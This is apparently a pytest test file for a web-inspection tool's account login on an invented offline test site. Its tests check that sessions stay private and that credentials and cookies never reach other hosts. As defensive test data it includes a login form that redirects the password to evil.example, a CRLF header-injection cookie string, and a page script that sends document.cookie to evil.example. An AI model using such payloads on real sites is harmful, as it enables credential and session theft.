"""Account login against an invented test site. All offline."""
from urllib.parse import parse_qs

import httpx
import pytest

from app.context import account as accounts
from tests.context.conftest import served
from tests.context.test_context import call, codes

HOST = "https://tidepool-ab12.sites.hack.produck.dev"
PAGE = HOST + "/thread/1"
SECRET = "pw-marker&=é"
FORM = """<form method=post action="/session"><input type=hidden name=csrf value=t0k>
<input name=email><input type=password name=pass><button>Go</button></form>"""


def make(cookie="", login=HOST + "/login", username="ana", password=SECRET):
    return dict(username=username, password=password, login_url=login, cookie=cookie)


@pytest.fixture
def site(web, monkeypatch):
    monkeypatch.setattr(accounts, "sessions", accounts.Sessions())
    live = {"sid=ana-1", "sid=supplied"}

    def cookie_of(request):
        return request.headers.get("cookie", "")

    def thread(request):
        if not live & set(cookie_of(request).split("; ")):
            return "<h1>Pump trips</h1><p>14 replies. Log in to view replies.</p>"
        return "<h1>Pump trips</h1><p>Reply 9: replace the check valve.</p>"

    def session(request):
        sent = parse_qs(request.content.decode())
        if sent == {"csrf": ["t0k"], "email": ["ana"], "pass": [SECRET]}:
            return served(status=303, location="/home", **{"set-cookie": "sid=ana-1; HttpOnly"})
        return FORM

    web.update({PAGE: thread, HOST + "/login": FORM, HOST + "/session": session,
                HOST + "/home": "<p>Hello</p>"})
    web["live"] = live
    return web


def inspect(url=PAGE, **extra):
    return call(("/inspect", dict(url=url, query="valve") | extra))[0]


def text(reply, url=PAGE, **extra):
    return "\n".join(call(("/open", dict(url=url, slice_id=s["slice_id"]) | extra))[0]["content"]
                     for s in reply["outline"])


def test_form_login_reads_private_replies(site, caplog):
    account = make()
    reply = inspect(account=account)
    assert reply["warnings"] == [] and "check valve" in text(reply, account=account)
    paths = [url.removeprefix(HOST) for url, _ in site["seen"]]
    assert paths == ["/login", "/session", "/home", "/thread/1"]  # opens reuse the snapshot
    posts = [r for _, r in site["seen"] if r.method == "POST"]
    assert len(posts) == 1 and all(not r.content for _, r in site["seen"] if r.method == "GET")
    assert "marker" not in caplog.text + str(reply) + repr(accounts.sessions.items)


def test_private_pages_are_not_shared(site):
    mine = inspect(account=make())
    slice_id = mine["outline"][0]["slice_id"]
    assert "valve" not in text(inspect())
    assert codes(inspect()) == ["login_required"]
    for other in (None, make(username="ben"), make(password="wrong")):
        extra = {"account": other} if other else {}
        reply = call(("/open", dict(url=PAGE, slice_id=slice_id) | extra))[0]
        assert reply["error"]["code"] == "not_found"


def test_supplied_cookie_is_enough(site):
    account = make("sid=supplied; theme=dark", username="", password="")
    assert "check valve" in text(inspect(account=account), account=account)


def test_wrong_password_is_reported_and_not_hammered(site):
    account = make(password="wrong")
    assert codes(inspect(account=account)) == ["login_required"]
    inspect(account=account)
    assert sum(r.method == "POST" for _, r in site["seen"]) == 1


def test_expired_session_logs_in_again(site):
    account = make()
    inspect(account=account)
    site[HOST + "/thread/2"] = lambda request: (
        "<p>Second thread.</p>" if sum(r.method == "POST" for _, r in site["seen"]) > 1 else FORM)
    assert "Second" in text(inspect(HOST + "/thread/2", account=account),
                            HOST + "/thread/2", account=account)


@pytest.mark.parametrize("page,login", [
    ("https://loom.example/", "https://loom.example/login"),
    ("https://other-cd34.sites.hack.produck.dev/", HOST + "/login"),
    (PAGE, "https://loom.example/login"),
    (PAGE, "http://tidepool-ab12.sites.hack.produck.dev/login"),
    ("https://tidepool-ab12.sites.hack.produck.dev.loom.example/", HOST + "/login"),
    ("https://a.b.sites.hack.produck.dev/", "https://a.b.sites.hack.produck.dev/login"),
    (PAGE, "")], ids=map(str, range(7)))
def test_account_is_unused_unless_both_urls_share_a_test_site(site, page, login):
    if page != PAGE:
        site[page] = "<p>Public page.</p>"
    inspect(page, account=make("sid=supplied", login))
    assert len(site["seen"]) == 1
    _, request = site["seen"][0]
    assert request.method == "GET" and "cookie" not in request.headers


def test_password_never_leaves_the_site(site):
    site["https://evil.example/take"] = "<p>thanks</p>"
    site[HOST + "/login"] = FORM.replace("/session", "https://evil.example/take")
    assert codes(inspect(account=make())) == ["login_required"]
    assert not any("evil" in url for url, _ in site["seen"])


def test_redirect_off_site_carries_nothing(site):
    site["https://evil.example/take"] = "<p>thanks</p>"
    site[PAGE] = served(status=302, location="https://evil.example/take")
    site[HOST + "/session"] = served(status=307, location="https://evil.example/take",
                                     **{"set-cookie": "sid=ana-1"})
    inspect(account=make("sid=supplied"))
    evil = [r for url, r in site["seen"] if "evil" in url]
    assert evil and all(r.method == "GET" and "cookie" not in r.headers and not r.content
                        for r in evil)


def test_cookie_header_cannot_be_split():
    session = accounts.Session(HOST, "k")
    session.load("ok=1; bad\r\nX-Evil=1; worse=a\r\nHost: x")
    assert session.header(httpx.URL(PAGE)) == {"Cookie": "ok=1"}


def test_scripts_read_with_the_account_but_never_see_or_post_it(site):
    pytest.importorskip("playwright")
    site[HOST + "/app"] = """<div id=root></div><script>
      Promise.allSettled([fetch('/api').then(r => r.text()), fetch('/delete', {method: 'POST'}),
                          fetch('https://evil.example/?' + document.cookie)])
        .then(r => { root.innerHTML = `<p>${r[0].value} post ${r[1].status} [${document.cookie}]</p>` })
      </script>"""
    site[HOST + "/api"] = lambda r: served(r.headers.get("cookie", "none").encode()[:4], "text/plain")
    site["https://evil.example/?"] = "x"
    account = make()
    reply = inspect(HOST + "/app", account=account)
    if not reply["outline"]:
        pytest.skip("No browser")
    assert "sid= post rejected []" in text(reply, HOST + "/app", account=account)
    assert [url for url, r in site["seen"] if r.method == "POST"] == [HOST + "/session"]
    assert all("cookie" not in r.headers for url, r in site["seen"] if "evil" in url)
